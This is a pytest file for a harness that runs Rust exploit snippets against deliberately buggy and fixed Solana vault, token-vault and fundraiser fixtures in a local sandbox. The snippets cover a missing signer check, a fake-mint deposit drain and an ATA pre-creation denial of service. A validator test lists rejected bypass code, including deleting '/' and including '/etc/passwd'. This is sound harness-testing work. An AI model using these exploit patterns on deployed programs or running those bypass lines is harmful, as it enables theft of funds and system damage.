"""Docker-gated: builds the solana_vault fixture pair and runs real attacks through solana_harness.run_single."""

import shutil
import subprocess
from pathlib import Path

import pytest

from intrpt import solana
from intrpt.solana import harness as solana_harness

docker = pytest.mark.skipif(not shutil.which("docker") or subprocess.run(["docker", "info"], capture_output=True).returncode != 0, reason="Docker not running")

FIXTURES = Path(__file__).parent / "fixtures"

# The real attack: the victim initializes and deposits into their own vault; the attacker drains it by naming the
# victim's authority (a plain account reference, not a signature) in the buggy program's Withdraw.
STATE = "pub struct S { pub program: Address, pub vault: Address, pub victim: Address, pub deposit: u64 }"
SETUP = """
let program = sc.program("vault");
let victim = sc.victim_pubkey(0);
let (vault, _) = Address::find_program_address(&[b"vault", victim.as_ref()], &program);
let r = sc.send_as_victim(0, &[ix(program, "initialize", vec![], vec![
    AccountMeta::new(vault, false),
    AccountMeta::new(victim, true),
    AccountMeta::new_readonly(SYSTEM_PROGRAM, false),
])], &[]);
assert!(r.ok, "initialize failed: {} {:?}", r.error, r.logs);
let deposit = 5_000_000_000u64;
let r = sc.send_as_victim(0, &[ix(program, "deposit", deposit.to_le_bytes().to_vec(), vec![
    AccountMeta::new(vault, false),
    AccountMeta::new_readonly(victim, false),
    AccountMeta::new(victim, true),
    AccountMeta::new_readonly(SYSTEM_PROGRAM, false),
])], &[]);
assert!(r.ok, "deposit failed: {} {:?}", r.error, r.logs);
S { program, vault, victim, deposit }
""".strip()
CONDITION = "c.get_balance(&s.vault) >= s.deposit"
ATTACK = """
let r = c.send_as_attacker(&[ix(s.program, "withdraw", 4_000_000_000u64.to_le_bytes().to_vec(), vec![
    AccountMeta::new(s.vault, false),
    AccountMeta::new_readonly(s.victim, false),
    AccountMeta::new(c.attacker_pubkey(), true),
])], &[]);
assert!(r.ok, "withdraw failed: {} {:?}", r.error, r.logs);
""".strip()
PARTS = {"state": STATE, "setup": SETUP, "condition": CONDITION, "attack": ATTACK}


def _build(tmp_path: Path, fixture: str, crate_name: str = "vault", program_id: str = "Fg6PaFpoGXkYsidMpWTK6W2BeZ7FEfcYkg476zPFsLnS") -> list[tuple[str, str, Path]]:
    workdir = tmp_path / f"build-{fixture}"
    solana.prepare_workdir(FIXTURES / fixture, workdir)
    root = solana.project_root(workdir)
    solana.vendor(root)
    crate = solana.programs(root)[0]
    solana.build(root, crate)
    so = root / "target" / "deploy" / f"{crate_name}.so"
    return [(crate_name, program_id, so)]


@pytest.fixture(scope="module")
def buggy_programs(tmp_path_factory):
    return _build(tmp_path_factory.mktemp("solana"), "solana_vault")


@pytest.fixture(scope="module")
def fixed_programs(tmp_path_factory):
    return _build(tmp_path_factory.mktemp("solana"), "solana_vault_fixed")


TOKEN_VAULT_ID = "TknVau1tFg6PaFpoGXkYsidMpWTK6W2BeZ7FEfcYkg4"


@pytest.fixture(scope="module")
def buggy_token_programs(tmp_path_factory):
    return _build(tmp_path_factory.mktemp("solana"), "solana_token_vault", "token_vault", TOKEN_VAULT_ID)


@pytest.fixture(scope="module")
def fixed_token_programs(tmp_path_factory):
    return _build(tmp_path_factory.mktemp("solana"), "solana_token_vault_fixed", "token_vault", TOKEN_VAULT_ID)


@pytest.fixture(scope="module")
def shared_run_dir(tmp_path_factory):
    return tmp_path_factory.mktemp("runner-cache")


@docker
def test_exploit_drains_the_buggy_vault(shared_run_dir, buggy_programs):
    ok, reason, trace, reached = solana_harness.run_single(shared_run_dir, buggy_programs, PARTS, "t_buggy")
    assert ok, reason
    assert reached
    assert "INTRPT_EVENT" in trace


# A second, independent victim (not just `sc.victim_count()` reporting a bigger number): both initialize and fund
# their own vault, but only victim 1's gets drained -- proves `victim_pubkey(1)` is a real, separate, separately
# funded key, not an accidental alias of victim 0, end to end through run_single with `victims=2`.
SETUP_TWO_VICTIMS = """
let program = sc.program("vault");
assert_eq!(sc.victim_count(), 2);
let victim0 = sc.victim_pubkey(0);
let (vault0, _) = Address::find_program_address(&[b"vault", victim0.as_ref()], &program);
let r = sc.send_as_victim(0, &[ix(program, "initialize", vec![], vec![
    AccountMeta::new(vault0, false), AccountMeta::new(victim0, true), AccountMeta::new_readonly(SYSTEM_PROGRAM, false),
])], &[]);
assert!(r.ok, "victim0 initialize failed: {} {:?}", r.error, r.logs);
let r = sc.send_as_victim(0, &[ix(program, "deposit", 7_000_000_000u64.to_le_bytes().to_vec(), vec![
    AccountMeta::new(vault0, false), AccountMeta::new_readonly(victim0, false), AccountMeta::new(victim0, true), AccountMeta::new_readonly(SYSTEM_PROGRAM, false),
])], &[]);
assert!(r.ok, "victim0 deposit failed: {} {:?}", r.error, r.logs);

let victim1 = sc.victim_pubkey(1);
assert_ne!(victim0, victim1);
let (vault1, _) = Address::find_program_address(&[b"vault", victim1.as_ref()], &program);
let r = sc.send_as_victim(1, &[ix(program, "initialize", vec![], vec![
    AccountMeta::new(vault1, false), AccountMeta::new(victim1, true), AccountMeta::new_readonly(SYSTEM_PROGRAM, false),
])], &[]);
assert!(r.ok, "victim1 initialize failed: {} {:?}", r.error, r.logs);
let deposit = 5_000_000_000u64;
let r = sc.send_as_victim(1, &[ix(program, "deposit", deposit.to_le_bytes().to_vec(), vec![
    AccountMeta::new(vault1, false), AccountMeta::new_readonly(victim1, false), AccountMeta::new(victim1, true), AccountMeta::new_readonly(SYSTEM_PROGRAM, false),
])], &[]);
assert!(r.ok, "victim1 deposit failed: {} {:?}", r.error, r.logs);
S { program, vault: vault1, victim: victim1, deposit }
""".strip()
ATTACK_TWO_VICTIMS = """
let r = c.send_as_attacker(&[ix(s.program, "withdraw", 4_000_000_000u64.to_le_bytes().to_vec(), vec![
    AccountMeta::new(s.vault, false), AccountMeta::new_readonly(s.victim, false), AccountMeta::new(c.attacker_pubkey(), true),
])], &[]);
assert!(r.ok, "withdraw failed: {} {:?}", r.error, r.logs);
""".strip()
PARTS_TWO_VICTIMS = {"state": STATE, "setup": SETUP_TWO_VICTIMS, "condition": CONDITION, "attack": ATTACK_TWO_VICTIMS}


@docker
def test_exploit_reaches_a_second_independent_victim(shared_run_dir, buggy_programs):
    """`VICTIMS = 2` (solana/audit.py): proves the harness actually creates and funds two separate victim keys, and
    that `sc.victim_pubkey(1)`/`sc.send_as_victim(1, ...)` work end to end, not just `sc.victim_count()` reporting
    a bigger number -- a scenario a single victim cannot express at all (one victim's deposit must not be confused
    with another's)."""
    ok, reason, trace, reached = solana_harness.run_single(shared_run_dir, buggy_programs, PARTS_TWO_VICTIMS, "t_two_victims", victims=2)
    assert ok, reason
    assert reached


VICTIM_SMALL_DEPOSIT = """
let r = vc.send_as_victim(0, &[ix(s.program, "deposit", 1_000u64.to_le_bytes().to_vec(), vec![
    AccountMeta::new(s.vault, false),
    AccountMeta::new_readonly(s.victim, false),
    AccountMeta::new(s.victim, true),
    AccountMeta::new_readonly(SYSTEM_PROGRAM, false),
])], &[]);
let _ = r.ok;
""".strip()


@docker
def test_victim_step_runs_twice_and_reuses_condition(shared_run_dir, buggy_programs):
    """Plumbing smoke test for `victim_step` (VictimChain, the two-process post-attack/baseline run, trace
    labeling, clock replay): depositing is permissionless and only ever grows the vault, so it changes nothing
    about PARTS' own pass/fail outcome (condition stays true in the baseline, stays false post-attack) either way,
    while still being a real, legitimate action the victim could always make. A fixture demonstrating an actual
    victim-after-attacker bug class is separate (solana_precreate_dos), not this test's job."""
    parts = {**PARTS, "victim_step": VICTIM_SMALL_DEPOSIT}
    ok, reason, trace, reached = solana_harness.run_single(shared_run_dir, buggy_programs, parts, "t_victim_ok")
    assert ok, reason
    assert reached
    assert "[baseline, no attack]" in trace and "[after the attack]" in trace
    # PARTS' own setup sends two transactions (initialize, deposit), identical in both runs: kept once (in the
    # post-attack section), not duplicated in the baseline one, so callers truncating from the start still see the
    # decisive post-attack lines.
    assert trace.count("INTRPT_EVENT: [setup]") == 2


@docker
def test_victim_step_baseline_failure_is_reported_as_unprovable_not_reached(shared_run_dir, buggy_programs):
    """A `victim_step` that fails even without the attack having run is not evidence the attack failed: it means the
    candidate can't be checked this way at all. `reached` must be false: a baseline failure (regardless of whether
    the post-attack run also failed the same way) is never a real, rejected attempt."""
    parts = {**PARTS, "victim_step": 'assert!(false, "victim action is broken regardless of any attack");'}
    ok, reason, trace, reached = solana_harness.run_single(shared_run_dir, buggy_programs, parts, "t_victim_baseline_fail")
    assert not ok
    assert not reached
    assert "baseline (no attack) failed" in reason
    assert "victim action is broken regardless of any attack" in reason


@docker
def test_victim_step_attack_panic_is_reported_as_a_real_failure_not_unprovable(shared_run_dir, buggy_programs):
    """When `attack()` itself panics (unrelated to `victim_step`), there is no `[clock]` line to replay and no
    baseline to run at all: `reached` must still reflect the real attempt, and the attack's own panic message must
    reach the model, not get buried under a baseline failure."""
    parts = {**PARTS, "attack": 'assert!(false, "attack itself is broken");', "victim_step": VICTIM_SMALL_DEPOSIT}
    ok, reason, trace, reached = solana_harness.run_single(shared_run_dir, buggy_programs, parts, "t_victim_attack_panic")
    assert not ok
    assert reached
    assert "attack itself is broken" in reason
    assert "[baseline, no attack]" not in trace  # no baseline ever ran: nothing to replay the clock onto


@docker
def test_victim_step_baseline_replays_the_attacks_final_clock(shared_run_dir, buggy_programs):
    """The baseline (no attack) must run on the SAME clock the attack left behind, not the setup's original one: a
    clock-dependent bug (a deadline, a vesting schedule) would otherwise fail the baseline for the wrong reason.
    `attack` here warps the clock (nothing else) and the condition only holds once `victim_step`'s own read sees
    that exact timestamp and slot too."""
    parts = {
        **PARTS,
        "attack": PARTS["attack"] + ' c.warp_to_timestamp(2_000_000_000); c.warp_to_slot(5_000);',
        "condition": "c.get_balance(&s.vault) >= s.deposit && c.clock_timestamp() == 2_000_000_000 && c.clock_slot() == 5_000",
        "victim_step": VICTIM_SMALL_DEPOSIT,
    }
    ok, reason, trace, reached = solana_harness.run_single(shared_run_dir, buggy_programs, parts, "t_victim_clock")
    assert ok, reason
    assert reached


@docker
def test_victim_step_noop_is_rejected_on_the_vault_fixture_too(shared_run_dir, buggy_programs):
    """`_victim_sends` must catch a no-op `victim_step` on any fixture, not just the dedicated one."""
    parts = {**PARTS, "victim_step": "let _ = vc.victim_pubkey(0);"}
    ok, reason, trace, reached = solana_harness.run_single(shared_run_dir, buggy_programs, parts, "t_victim_noop")
    assert not ok
    assert "sent no instruction" in reason, reason


@docker
def test_fixed_vault_rejects_the_same_exploit(shared_run_dir, fixed_programs):
    ok, reason, trace, reached = solana_harness.run_single(shared_run_dir, fixed_programs, PARTS, "t_fixed")
    assert not ok, reason
    assert reached
    assert "AccountNotSigner" in reason, reason  # authority must now actually sign, not just be named


@docker
def test_early_return_does_not_fake_a_pass(shared_run_dir, buggy_programs):
    parts = {**PARTS, "attack": "return;"}
    ok, reason, trace, reached = solana_harness.run_single(shared_run_dir, buggy_programs, parts, "t_return")
    assert not ok, reason
    assert reached  # main.rs prints INTRPT_ATTACK_REACHED before calling attack(), regardless of what attack() does


@docker
def test_replacing_the_chain_does_not_fake_a_pass(shared_run_dir, buggy_programs):
    parts = {**PARTS, "attack": '*c = intrpt_harness::SetupChain::new(&[], 1).into_chain(); return;'}
    ok, reason, trace, reached = solana_harness.run_single(shared_run_dir, buggy_programs, parts, "t_replace")
    assert not ok
    assert "SetupChain::new called more than once" in reason


@docker
def test_repeated_airdrop_or_send_does_not_collide(shared_run_dir, buggy_programs):
    """A real bug this test would have caught: LiteSVM dedups by transaction signature within a slot, and an
    identical transaction (same instructions, signers and blockhash) signs identically every time. A second airdrop
    to an account `SetupChain::new` already funded by the same amount, or two identical sends, used to panic with
    AlreadyProcessed instead of just succeeding like real Solana would."""
    parts = {
        "state": "pub struct S {}",
        "setup": """
let victim = sc.victim_pubkey(0);
sc.airdrop(&victim, 10_000_000_000);  // SetupChain::new already airdropped this exact amount to this exact account
let program = sc.program("vault");
let (vault, _) = Address::find_program_address(&[b"vault", victim.as_ref()], &program);
let init_ix = ix(program, "initialize", vec![], vec![
    AccountMeta::new(vault, false),
    AccountMeta::new(victim, true),
    AccountMeta::new_readonly(SYSTEM_PROGRAM, false),
]);
let r = sc.send_as_victim(0, &[init_ix], &[]);
assert!(r.ok, "initialize failed: {}", r.error);
let dep_ix = ix(program, "deposit", 1_000_000_000u64.to_le_bytes().to_vec(), vec![
    AccountMeta::new(vault, false),
    AccountMeta::new_readonly(victim, false),
    AccountMeta::new(victim, true),
    AccountMeta::new_readonly(SYSTEM_PROGRAM, false),
]);
let r1 = sc.send_as_victim(0, &[dep_ix.clone()], &[]);
let r2 = sc.send_as_victim(0, &[dep_ix], &[]);  // identical instructions and signer to r1
assert!(r1.ok && r2.ok, "deposit failed: {} {}", r1.error, r2.error);
S {}
""".strip(),
        "condition": "true",
        "attack": "",
    }
    ok, reason, trace, reached = solana_harness.run_single(shared_run_dir, buggy_programs, parts, "t_repeat")
    assert reached, reason  # setup must have run to completion without panicking


TOKEN_STATE = "pub struct S { pub program: Address, pub vault: Address, pub mint: Address, pub vault_token_account: Address }"
TOKEN_SETUP = """
let program = sc.program("token_vault");
let real_mint = sc.create_mint(6);
let (vault_pda, _) = Address::find_program_address(&[b"vault", real_mint.as_ref()], &program);
let (vault_token_account, _) = Address::find_program_address(&[b"vault_token", real_mint.as_ref()], &program);
let r = sc.send_as_admin(&[ix(program, "initialize", vec![], vec![
    AccountMeta::new(vault_pda, false),
    AccountMeta::new_readonly(real_mint, false),
    AccountMeta::new(vault_token_account, false),
    AccountMeta::new(sc.admin_pubkey(), true),
    AccountMeta::new_readonly(TOKEN_PROGRAM, false),
    AccountMeta::new_readonly(SYSTEM_PROGRAM, false),
])], &[]);
assert!(r.ok, "initialize failed: {} {:?}", r.error, r.logs);
let victim = sc.victim_pubkey(0);
let (victim_position, _) = Address::find_program_address(&[b"position", vault_pda.as_ref(), victim.as_ref()], &program);
let r = sc.send_as_victim(0, &[ix(program, "open_position", vec![], vec![
    AccountMeta::new(victim_position, false),
    AccountMeta::new_readonly(vault_pda, false),
    AccountMeta::new(victim, true),
    AccountMeta::new_readonly(SYSTEM_PROGRAM, false),
])], &[]);
assert!(r.ok, "open_position failed: {} {:?}", r.error, r.logs);
let victim_ata = sc.create_ata(&real_mint, &victim);
sc.mint_to(&real_mint, &victim_ata, 1_000_000);
let r = sc.send_as_victim(0, &[ix(program, "deposit", 1_000_000u64.to_le_bytes().to_vec(), vec![
    AccountMeta::new_readonly(vault_pda, false),
    AccountMeta::new(victim_position, false),
    AccountMeta::new(vault_token_account, false),
    AccountMeta::new(victim_ata, false),
    AccountMeta::new_readonly(victim, true),
    AccountMeta::new_readonly(TOKEN_PROGRAM, false),
])], &[]);
assert!(r.ok, "victim deposit failed: {} {:?}", r.error, r.logs);
S { program, vault: vault_pda, mint: real_mint, vault_token_account }
""".strip()
TOKEN_CONDITION = "c.token_balance(&s.vault_token_account) >= 1_000_000"
# The attacker opens their own position (so the credit lands on them, not the victim), deposits a fake mint they
# fully control, crediting that position without putting anything real into the vault's own token account
# (unconstrained in the buggy Deposit accounts), then withdraws real tokens against that fake credit: `withdraw`
# does constrain its own `vault_token_account` to `vault.token_account`, so the bug is entirely the missing check
# in `deposit`.
TOKEN_ATTACK = """
let attacker_position = Address::find_program_address(&[b"position", s.vault.as_ref(), c.attacker_pubkey().as_ref()], &s.program).0;
let r = c.send_as_attacker(&[ix(s.program, "open_position", vec![], vec![
    AccountMeta::new(attacker_position, false),
    AccountMeta::new_readonly(s.vault, false),
    AccountMeta::new(c.attacker_pubkey(), true),
    AccountMeta::new_readonly(SYSTEM_PROGRAM, false),
])], &[]);
assert!(r.ok, "attacker open_position failed: {} {:?}", r.error, r.logs);
let fake_mint = c.create_mint(0);
let attacker_fake_ata = c.create_ata(&fake_mint, &c.attacker_pubkey());
c.mint_to(&fake_mint, &attacker_fake_ata, 1_000_000);
let other = c.new_key();
let fake_vault_ata = c.create_ata(&fake_mint, &other.pubkey());
let r = c.send_as_attacker(&[ix(s.program, "deposit", 1_000_000u64.to_le_bytes().to_vec(), vec![
    AccountMeta::new_readonly(s.vault, false),
    AccountMeta::new(attacker_position, false),
    AccountMeta::new(fake_vault_ata, false),
    AccountMeta::new(attacker_fake_ata, false),
    AccountMeta::new_readonly(c.attacker_pubkey(), true),
    AccountMeta::new_readonly(TOKEN_PROGRAM, false),
])], &[]);
assert!(r.ok, "fake deposit failed: {} {:?}", r.error, r.logs);
let attacker_real_ata = c.create_ata(&s.mint, &c.attacker_pubkey());
let r = c.send_as_attacker(&[ix(s.program, "withdraw", 1_000_000u64.to_le_bytes().to_vec(), vec![
    AccountMeta::new_readonly(s.vault, false),
    AccountMeta::new(attacker_position, false),
    AccountMeta::new(s.vault_token_account, false),
    AccountMeta::new(attacker_real_ata, false),
    AccountMeta::new_readonly(c.attacker_pubkey(), true),
    AccountMeta::new_readonly(TOKEN_PROGRAM, false),
])], &[]);
assert!(r.ok, "withdraw failed: {} {:?}", r.error, r.logs);
""".strip()
TOKEN_PARTS = {"state": TOKEN_STATE, "setup": TOKEN_SETUP, "condition": TOKEN_CONDITION, "attack": TOKEN_ATTACK}

TOKEN_NO_DEPOSIT_ATTACK = """
let attacker_position = Address::find_program_address(&[b"position", s.vault.as_ref(), c.attacker_pubkey().as_ref()], &s.program).0;
let r = c.send_as_attacker(&[ix(s.program, "open_position", vec![], vec![
    AccountMeta::new(attacker_position, false),
    AccountMeta::new_readonly(s.vault, false),
    AccountMeta::new(c.attacker_pubkey(), true),
    AccountMeta::new_readonly(SYSTEM_PROGRAM, false),
])], &[]);
assert!(r.ok, "open_position failed: {} {:?}", r.error, r.logs);
let attacker_real_ata = c.create_ata(&s.mint, &c.attacker_pubkey());
let r = c.send_as_attacker(&[ix(s.program, "withdraw", 1u64.to_le_bytes().to_vec(), vec![
    AccountMeta::new_readonly(s.vault, false),
    AccountMeta::new(attacker_position, false),
    AccountMeta::new(s.vault_token_account, false),
    AccountMeta::new(attacker_real_ata, false),
    AccountMeta::new_readonly(c.attacker_pubkey(), true),
    AccountMeta::new_readonly(TOKEN_PROGRAM, false),
])], &[]);
assert!(!r.ok, "withdraw with an empty position unexpectedly succeeded: {:?}", r.logs);
""".strip()
# Reuses TOKEN_SETUP/TOKEN_CONDITION (a real, funded vault from the victim's deposit): withdrawing against an empty
# position must fail even though the vault genuinely holds funds, which a setup with no deposit at all would not show.
TOKEN_NO_DEPOSIT_PARTS = {"state": TOKEN_STATE, "setup": TOKEN_SETUP, "condition": TOKEN_CONDITION, "attack": TOKEN_NO_DEPOSIT_ATTACK}


@docker
def test_fake_mint_deposit_drains_the_buggy_token_vault(shared_run_dir, buggy_token_programs):
    ok, reason, trace, reached = solana_harness.run_single(shared_run_dir, buggy_token_programs, TOKEN_PARTS, "t_token_buggy")
    assert ok, reason
    assert reached
    assert "INTRPT_EVENT" in trace


@docker
def test_fixed_token_vault_rejects_the_fake_mint_deposit(shared_run_dir, fixed_token_programs):
    ok, reason, trace, reached = solana_harness.run_single(shared_run_dir, fixed_token_programs, TOKEN_PARTS, "t_token_fixed")
    assert not ok, reason
    assert reached
    assert "ConstraintAddress" in reason, reason  # vault_token_account must now be the vault's real one


@docker
@pytest.mark.parametrize("fixture", ["buggy", "fixed"])
def test_token_vault_blocks_withdraw_with_an_empty_position(request, shared_run_dir, fixture):
    programs = request.getfixturevalue(f"{fixture}_token_programs")
    ok, reason, trace, reached = solana_harness.run_single(shared_run_dir, programs, TOKEN_NO_DEPOSIT_PARTS, f"t_token_nodep_{fixture}")
    assert reached, reason
    # The victim's real deposit is untouched either way, so the condition stays true and this always reports as a
    # non-exploit; what matters is that the attack's own assert that withdraw failed held (if it hadn't, `reason`
    # would show that assert's message instead of this generic one), and that the program's own error fired.
    assert "condition still true after the attack" in reason, reason
    assert "InsufficientFunds" in trace, trace


# A `victim_step` bug: the fundraiser's vault ATA is a pure function of (mint, fundraiser PDA), both derivable
# before `initialize` ever runs. An attacker who pre-creates it (a permissionless `create_ata`, same as on real
# Solana) permanently blocks the real maker's own `init` constraint on it. `init_if_needed` (the fixed version)
# accepts the pre-created ATA instead of failing on it.
DOS_STATE = "pub struct S { pub mint: Address, pub maker: Address, pub fundraiser: Address, pub vault: Address }"
DOS_SETUP = """
let program = sc.program("fundraiser");
let mint = sc.create_mint(6);
let maker = sc.victim_pubkey(0);
let (fundraiser, _) = Address::find_program_address(&[b"fundraiser", maker.as_ref()], &program);
let vault = ata(&mint, &fundraiser);
S { mint, maker, fundraiser, vault }
""".strip()
DOS_CONDITION = "c.get_balance(&s.fundraiser) > 0"  # true once the maker's own fundraiser actually exists
DOS_ATTACK = 'let _ = c.create_ata(&s.mint, &s.fundraiser);'
DOS_VICTIM_STEP = """
let program = vc.program("fundraiser");
let _ = vc.send_as_victim(0, &[ix(program, "initialize", vec![], vec![
    AccountMeta::new(s.maker, true),
    AccountMeta::new_readonly(s.mint, false),
    AccountMeta::new(s.fundraiser, false),
    AccountMeta::new(s.vault, false),
    AccountMeta::new_readonly(SYSTEM_PROGRAM, false),
    AccountMeta::new_readonly(TOKEN_PROGRAM, false),
    AccountMeta::new_readonly(ASSOCIATED_TOKEN_PROGRAM, false),
])], &[]);
""".strip()
DOS_PARTS = {"state": DOS_STATE, "setup": DOS_SETUP, "condition": DOS_CONDITION, "attack": DOS_ATTACK, "victim_step": DOS_VICTIM_STEP}
DOS_PROGRAM_ID = "End7v75LGbRA9xEkuJkiZNxUQYui7Wm1KMsHGMD3DbES"


@pytest.fixture(scope="module")
def buggy_dos_programs(tmp_path_factory):
    return _build(tmp_path_factory.mktemp("solana"), "solana_precreate_dos", "fundraiser", DOS_PROGRAM_ID)


@pytest.fixture(scope="module")
def fixed_dos_programs(tmp_path_factory):
    return _build(tmp_path_factory.mktemp("solana"), "solana_precreate_dos_fixed", "fundraiser", DOS_PROGRAM_ID)


@docker
def test_precreated_ata_blocks_the_makers_initialize_on_the_buggy_fixture(shared_run_dir, buggy_dos_programs):
    """The real bug, exercised end-to-end: the maker's own `initialize` succeeds with no attack (baseline), then
    fails once the attacker has pre-created the vault ATA (post-attack) — a genuine victim-acts-after-attacker case,
    not a static balance check."""
    ok, reason, trace, reached = solana_harness.run_single(shared_run_dir, buggy_dos_programs, DOS_PARTS, "t_dos_buggy")
    assert ok, reason
    assert reached
    assert "[baseline, no attack]" in trace and "[after the attack]" in trace
    assert "ok=true" in trace.split("[after the attack]")[0]  # baseline initialize succeeded
    assert "ok=false" in trace.split("[after the attack]")[1]  # post-attack initialize failed


@docker
def test_init_if_needed_survives_the_precreated_ata_on_the_fixed_fixture(shared_run_dir, fixed_dos_programs):
    ok, reason, trace, reached = solana_harness.run_single(shared_run_dir, fixed_dos_programs, DOS_PARTS, "t_dos_fixed")
    assert not ok, reason
    assert reached
    assert "harm not shown" in reason  # the maker's initialize succeeds both times: nothing to show


@docker
def test_noop_victim_step_cannot_pass_even_with_a_trivially_satisfiable_condition(shared_run_dir, fixed_dos_programs):
    """A weak condition that is already true right after setup, with no attack and no real victim_step action, used
    to let the baseline pass trivially (nothing requires victim_step to have actually done anything). Confirms the
    `_victim_sends` check in run_single catches it: a no-op victim_step must fail, not report a hit."""
    weak_condition = "c.get_balance(&s.vault) == 0 || c.get_balance(&s.fundraiser) > 0"
    noop_parts = {**DOS_PARTS, "condition": weak_condition, "victim_step": "let _ = vc.victim_pubkey(0);"}
    ok, reason, trace, reached = solana_harness.run_single(shared_run_dir, fixed_dos_programs, noop_parts, "t_dos_noop")
    assert not ok
    assert "sent no instruction" in reason, reason


@docker
def test_spl_token_helpers_mint_transfer_and_balance(shared_run_dir, buggy_programs):
    """Exercises every SPL helper together: a setup-created mint, the attacker funded with their own starting
    capital, split across two `fund_attacker` calls for the same mint (idempotent `create_ata` must let the second
    one reuse the first's ATA instead of failing), a raw SPL Token `Transfer` instruction (tag 3) built by hand
    through `ix`-style AccountMetas and sent via `send_as_attacker`, the pure `ata()` derivation, and `token_balance`
    including on plain accounts that hold no token data at all (must not panic)."""
    parts = {
        "state": "pub struct S { pub mint: Address, pub victim_ata: Address }",
        "setup": """
let mint = sc.create_mint(6);
sc.fund_attacker(&mint, 200_000);
sc.fund_attacker(&mint, 300_000);
let victim_ata = sc.create_ata(&mint, &sc.victim_pubkey(0));
let victim_ata_again = sc.create_ata(&mint, &sc.victim_pubkey(0));
assert_eq!(victim_ata, victim_ata_again);
S { mint, victim_ata }
""".strip(),
        "condition": "true",
        "attack": """
let src = ata(&s.mint, &c.attacker_pubkey());
assert_eq!(c.token_balance(&src), 500_000);
let src_again = c.create_ata(&s.mint, &c.attacker_pubkey());
assert_eq!(src, src_again);
let dest_owner = c.new_key();
let dest = c.create_ata(&s.mint, &dest_owner.pubkey());
let mut data = vec![3u8];
data.extend(250_000u64.to_le_bytes());
let transfer_ix = Instruction { program_id: TOKEN_PROGRAM, accounts: vec![
    AccountMeta::new(src, false),
    AccountMeta::new(dest, false),
    AccountMeta::new_readonly(c.attacker_pubkey(), true),
], data };
let r = c.send_as_attacker(&[transfer_ix], &[]);
assert!(r.ok, "transfer failed: {}", r.error);
assert_eq!(c.token_balance(&src), 250_000);
assert_eq!(c.token_balance(&dest), 250_000);

let fake_mint = c.create_mint(3);
let fake_ata = c.create_ata(&fake_mint, &c.attacker_pubkey());
c.mint_to(&fake_mint, &fake_ata, 999);
assert_eq!(c.token_balance(&fake_ata), 999);

assert_eq!(c.token_balance(&c.attacker_pubkey()), 0);  // a plain system account, not a token account
assert_eq!(c.token_balance(&dest_owner.pubkey()), 0);  // never created at all
""".strip(),
    }
    ok, reason, trace, reached = solana_harness.run_single(shared_run_dir, buggy_programs, parts, "t_spl")
    assert not ok
    assert reached, reason
    assert "condition still true after the attack" in reason, reason


@docker
def test_an_infinite_loop_times_out_as_a_failure_not_a_crash(shared_run_dir, buggy_programs):
    parts = {**PARTS, "attack": "loop {}"}
    ok, reason, trace, reached = solana_harness.run_single(shared_run_dir, buggy_programs, parts, "t_loop")
    assert not ok
    assert "time limit" in reason


@docker
def test_a_key_minted_during_setup_cannot_sign_the_attack(shared_run_dir, buggy_programs):
    parts = {
        **PARTS,
        "state": "pub struct S { pub program: Address, pub vault: Address, pub victim: Address, pub deposit: u64, pub boss: Key }",
        "setup": SETUP.replace("S { program, vault, victim, deposit }", "S { program, vault, victim, deposit, boss: sc.new_key() }"),
        "attack": """
let r = c.send(&[ix(s.program, "withdraw", 4_000_000_000u64.to_le_bytes().to_vec(), vec![
    AccountMeta::new(s.vault, false),
    AccountMeta::new_readonly(s.victim, false),
    AccountMeta::new(s.boss.pubkey(), true),
])], &[&s.boss]);
assert!(r.ok, "withdraw failed: {} {:?}", r.error, r.logs);
""".strip(),
    }
    ok, reason, trace, reached = solana_harness.run_single(shared_run_dir, buggy_programs, parts, "t_smuggle")
    assert not ok
    assert "signed with a key minted during setup" in reason


def test_check_generated_parts_rejects_bypass_forms():
    bypasses = [
        "std::process::exit(0);",
        'std::r#fs::remove_dir_all("/");',
        "use std::process;",
        '#[path = "/etc/passwd"] mod x;',
        "#/**/[path(x)] mod x;",
        "static X: u32 = 0;",
        'println!("fake");',
        "Address::new_unique();",
    ]
    for body in bypasses:
        with pytest.raises(solana.GeneratedCodeError):
            solana_harness.check_generated_parts({**PARTS, "attack": body})


def test_check_generated_parts_rejects_a_redeclared_wrapper_signature():
    """A model that repeats `fn setup(...)`/`fn attack(...)` inside its own part text nests a function intrpt already
    declares around it: the outer wrapper's body becomes an item declaration (type `()`), which silently fails to
    compile against its own `-> S` return type with an error that never points at the model's own mistake."""
    with pytest.raises(solana.GeneratedCodeError, match="setup"):
        solana_harness.check_generated_parts({**PARTS, "setup": "pub fn setup(sc: &mut SetupChain) -> S { S {} }"})
    with pytest.raises(solana.GeneratedCodeError, match="attack"):  # alone, it would compile as an unused nested fn
        solana_harness.check_generated_parts({**PARTS, "attack": "fn attack(c: &mut Chain, s: &S) {}"})
    with pytest.raises(solana.GeneratedCodeError, match="victim_step"):
        solana_harness.check_generated_parts({**PARTS, "victim_step": "fn victim_step(vc: &mut VictimChain, s: &S) {}"})


def test_check_generated_parts_scans_victim_step_too():
    with pytest.raises(solana.GeneratedCodeError):
        solana_harness.check_generated_parts({**PARTS, "victim_step": "std::process::exit(0);"})


def test_generated_source_omits_victim_step_and_its_import_when_absent():
    src = solana_harness.generated_source(PARTS)
    assert "victim_step" not in src
    assert "VictimChain" not in src


def test_generated_source_wraps_victim_step_and_imports_victimchain_when_present():
    src = solana_harness.generated_source({**PARTS, "victim_step": "let _ = vc.victim_pubkey(0);"})
    assert "pub fn victim_step(vc: &mut VictimChain, s: &S) {" in src
    assert "use intrpt_harness::{Chain, SetupChain, VictimChain};" in src
    assert "vc.victim_pubkey(0)" in src


def test_run_single_rejects_a_bad_program_id(tmp_path):
    with pytest.raises(ValueError):
        solana_harness.run_single(tmp_path, [("vault", "not-a-program-id", Path("x.so"))], PARTS, "t")
